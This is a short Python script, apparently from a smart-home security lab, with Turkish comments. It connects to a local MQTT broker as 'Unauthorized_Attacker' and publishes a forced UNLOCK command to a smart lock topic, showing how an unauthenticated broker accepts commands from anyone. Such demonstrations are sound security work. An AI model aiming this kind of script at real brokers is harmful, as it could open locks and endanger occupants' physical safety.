# Dosya Yolu: attack_scripts/unauthorized_command.py
import time
import paho.mqtt.client as mqtt

# Paho-MQTT v2.0+ sürüm uyumluluğu için callback API sürümünü belirtiyoruz
try:
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION1, "Unauthorized_Attacker")
except AttributeError:
    # Eski sürüm paho-mqtt kullananlar için yedek tanım
    client = mqtt.Client("Unauthorized_Attacker")

# localhost yerine 127.0.0.1 bağlandık
client.connect("127.0.0.1", 1883, 60)

client.loop_start()

target_topic = "smart_home/lock/command"
payload = "UNLOCK_FORCED_BY_ATTACKER"

print("Yetkisiz komut gönderiliyor...")
client.publish(target_topic, payload)

time.sleep(1)
print("Komut iletildi!")
client.loop_stop()
client.disconnect()
